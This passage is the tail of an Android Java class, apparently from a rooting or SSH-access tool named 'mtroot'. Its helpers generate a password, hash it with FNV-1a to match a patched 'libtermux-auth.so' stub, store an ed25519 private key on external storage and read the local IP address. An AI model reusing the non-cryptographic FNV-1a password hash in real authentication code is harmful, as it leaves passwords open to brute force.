        return (b[o] & 0xff) | ((b[o + 1] & 0xff) << 8);
    }

    private static boolean regionEquals(byte[] b, int o, byte[] w) {
        if (o + w.length > b.length) return false;
        for (int i = 0; i < w.length; i++) if (b[o + i] != w[i]) return false;
        return true;
    }

    // ---------------------------------------------------------------- helpers

    private SharedPreferences prefs() {
        return getSharedPreferences("mtroot", MODE_PRIVATE);
    }

    private static String genPassword() {
        SecureRandom r = new SecureRandom();
        StringBuilder sb = new StringBuilder(12);
        for (int i = 0; i < 12; i++) sb.append(PW_CHARS.charAt(r.nextInt(PW_CHARS.length())));
        return sb.toString();
    }

    /** FNV-1a 64-bit of the password as 16 lowercase hex chars (matches the stub in libtermux-auth.so). */
    private static String pwHashHex(String pw) {
        long h = 0xcbf29ce484222325L;
        for (byte b : pw.getBytes(StandardCharsets.UTF_8)) {
            h ^= (b & 0xff);
            h *= 0x100000001b3L;
        }
        return String.format("%016x", h);
    }

    private File externalKeyFile() {
        File d = getExternalFilesDir(null);
        if (d == null) d = getFilesDir();
        return new File(d, "mtroot_id_ed25519");
    }

    private void savePrivateKey(String pem) throws IOException {
        writePrivate(externalKeyFile(), pem);
        writePrivate(new File(getFilesDir(), "mtroot_id_ed25519"), pem);
        appendLog("[*] 私钥已保存: " + externalKeyFile().getAbsolutePath()
                + "（" + pem.length() + " 字节）");
    }

    private void writePrivate(File f, String content) throws IOException {
        File parent = f.getParentFile();
        if (parent != null) parent.mkdirs();
        FileOutputStream fo = new FileOutputStream(f);
        try {
            fo.write(content.getBytes(StandardCharsets.UTF_8));
        } finally {
            fo.close();
        }
        f.setReadable(false, false);
        f.setReadable(true, true);
        f.setWritable(false, false);
        f.setWritable(true, true);
    }

    private String localIp() {
        try {
            Enumeration<NetworkInterface> ifs = NetworkInterface.getNetworkInterfaces();
            String fallback = null;
            while (ifs != null && ifs.hasMoreElements()) {
                NetworkInterface ni = ifs.nextElement();
                if (!ni.isUp() || ni.isLoopback()) continue;
                Enumeration<InetAddress> addrs = ni.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    InetAddress a = addrs.nextElement();
                    if (a instanceof Inet4Address && !a.isLoopbackAddress()) {
                        if (a.isSiteLocalAddress()) return a.getHostAddress();
                        if (fallback == null) fallback = a.getHostAddress();
                    }
                }
            }
            return fallback != null ? fallback : "127.0.0.1";
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte v : b) sb.append(String.format("%02x", v & 0xff));
        return sb.toString();
    }
}
